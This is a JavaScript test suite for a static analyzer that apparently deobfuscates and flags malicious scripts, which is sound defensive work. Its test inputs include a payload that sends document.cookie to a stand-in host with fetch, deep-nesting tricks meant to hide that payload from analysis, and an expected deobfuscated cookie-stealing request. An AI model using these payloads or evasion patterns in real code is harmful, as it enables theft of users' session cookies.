import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { parse } from 'acorn';
import { analyzeSync as analyze } from '../src/index.js';
import { mangledLoader, selfDefiningLoader, wrappedLoader } from './helpers/obfuscated.js';

const read = (path) => readFileSync(new URL(path, import.meta.url), 'utf8');
const parses = (code) => {
  try { parse(code, { ecmaVersion: 'latest', sourceType: 'module', allowHashBang: true }); return true; } catch { /* try as a script */ }
  try { parse(code, { ecmaVersion: 'latest', sourceType: 'script', allowHashBang: true }); return true; } catch (error) { return error.message; }
};

test('property rewriting keeps parenthesised and numeric receivers valid', () => {
  assert.equal(analyze('(a || b)["push"](c);').deobfuscated.code, '(a || b).push(c);');
  assert.equal(analyze('(function () {})["call"](x);').deobfuscated.code, '(function () {}).call(x);');
  assert.equal(parses(analyze('var s = 1["toFixed"](2), t = (1)["toFixed"](2), u = a /* c */ ["b"];').deobfuscated.code), true);
});

const sources = [
  ...readdirSync(new URL('./fixtures/encoded/', import.meta.url)).map((name) => [`fixture ${name}`, read(`./fixtures/encoded/${name}`)]),
  ['generated self-defining loader', selfDefiningLoader()],
  ['generated wrapped loader', wrappedLoader()],
  ['generated loader with reused short names', mangledLoader()],
  ...['websocket-backdoor', 'skimmer', 'string-array', 'clipper'].map((name) => [`sample ${name}`, read(`../web/samples/${name}.txt`)]),
  ['acorn', read('../node_modules/acorn/dist/acorn.js')],
  ['acorn-walk', read('../node_modules/acorn-walk/dist/walk.js')],
  ['prettier standalone', read('../node_modules/prettier/standalone.js')],
  ['prettier babel plugin', read('../node_modules/prettier/plugins/babel.js')],
];
for (const [label, source] of sources) {
  test(`readable source still parses: ${label}`, () => {
    assert.equal(parses(analyze(source).deobfuscated.code), true);
  });
}

const payload = ';eval(z);fetch("https://c.example/",{body:document.cookie})';
for (const [label, source] of [
  ['a 30000-link member chain', `x${'.y'.repeat(30000)}${payload}`],
  ['a 30000-link call chain', `f${'()'.repeat(30000)}${payload}`],
  ['a 30000-term sum', `var s = a${' + b'.repeat(30000)}${payload}`],
  ['a 3000-deep array', `var s = ${'['.repeat(3000)}${']'.repeat(3000)}${payload}`],
]) {
  test(`code hidden behind ${label} is still found or the report says it could not look`, () => {
    const report = analyze(source);
    const ids = report.findings.map((finding) => finding.id);
    if (!ids.includes('dynamic-code-execution')) {
      assert.equal(report.verdict.confidence, 'low');
      assert.notEqual(report.risk, 'none');
    }
  });
}

for (const source of [
  'eval(decodeURIComponent("%"));',
  'var a = decodeURI("%E0%A4%A"); var b = unescape("%u"); eval(a + b);',
  'var a = JSON.parse("{"); eval(a);',
  'var r = new RegExp("("); var s = "x".replace(RegExp("["), "y"); eval(s);',
  'var a = "x".repeat(-1), b = "x".padStart(1e9), c = new Array(-1), d = (1).toString(99), e = (1).toFixed(999); eval(a + b + c + d + e);',
  'window["__proto__"]; window["constructor"]("x"); "a"["hasOwnProperty"]("b"); ({})["__proto__"]["polluted"] = 1; [].constructor.prototype.x; eval(q);',
  'var o = {}; o["toString"] = 1; var k = "valueOf"; eval(o[k] + String[k] + Math["constructor"] + [][k]);',
  'var a = atob("%%%"), b = String.fromCharCode(1e12, -1, NaN), c = "a".charAt({}), d = parseInt("x", 99); eval(a + b + c + d);',
  'var a = [1, 2].join({}), b = "abc".split("", -5), c = "abc".slice({}, []), d = "x".normalize("bad"), e = "x".localeCompare(); eval(a + b + c + d + e);',
  'eval(String.fromCodePoint(-1) + String.raw`${1}` + "a".at(1e9) + "\\ud800".toWellFormed?.());',
]) {
  test(`hostile arguments to modelled functions never escape as errors: ${source.slice(0, 48)}`, () => {
    const report = analyze(source);
    assert.ok(report.findings.some((finding) => finding.id === 'dynamic-code-execution'));
  });
}

// Lookup wrappers are read and control-flow flattening is undone, so these presets are read as fully as
// the default one: the same request, with the same data, is found without running anything.
for (const name of ['obfuscator-medium', 'obfuscator-high']) {
  test(`${name} preset is read statically as fully as the default preset`, () => {
    const report = analyze(read(`./fixtures/encoded/${name}.js.txt`));
    const plain = analyze(read('./fixtures/encoded/obfuscator-default.js.txt'));
    const found = report.findings.map((finding) => finding.id);
    for (const finding of plain.findings) assert.ok(found.includes(finding.id), `${finding.id} in ${found}`);
    assert.ok(found.includes('data-exfiltration') && found.includes('network-request'), found.join());
    assert.ok(report.indicators.urls.includes('https://collect.example.net/log'));
    assert.match(report.deobfuscated.code, /fetch\(endpoint, ?\{'method':"POST",'body':document\.cookie \+ \w+\}\)/);
    assert.doesNotMatch(report.deobfuscated.code, /'[A-Za-z]{5}':function/, 'no helper table is left');
    assert.equal(report.verdict.confidence, 'medium', report.verdict.reasons.join(' | '));
    assert.match(report.verdict.reasons.join(), /could not be resolved statically/);
    assert.ok(!found.includes('opaque-code'));
    assert.equal(report.risk, 'high');
  });
}

test('JJEncode and AAEncode signatures are reported as unreadable', () => {
  for (const source of ['$=~[];$={___:++$,$$$$:(![]+"")[$]};$.$_=($.$_=$+"")[$.$_$];', 'ﾟωﾟﾉ= /｀ｍ´）ﾉ ~┻━┻   //*´∇｀*/ [\'_\']; o=(ﾟｰﾟ)  =_=3;']) {
    const report = analyze(source);
    assert.equal(report.verdict.confidence, 'low');
    assert.notEqual(report.risk, 'none');
  }
});

test('a string array with a corrupted entry does not throw', () => {
  const fixture = read('./fixtures/encoded/obfuscator-base64.js.txt');
  const entry = /'([A-Za-z0-9+/=]{6,})'/.exec(fixture);
  const report = analyze(fixture.replace(entry[1], '/w==/w==\\xff'));
  assert.ok(['unknown', 'none', 'low', 'medium', 'high', 'critical'].includes(report.risk));
});

test('a page of a hundred thousand script tags is analyzed to the end', () => {
  // That its cost grows in step with the page is measured in hardening.test.js, without a limit in seconds.
  const source = `<html>${'<script>a()</script>'.repeat(100000)}<script>eval(x)</script></html>`;
  const report = analyze(source);
  assert.equal(report.input.kind, 'html');
  assert.ok(report.findings.some((finding) => finding.id === 'dynamic-code-execution'));
});
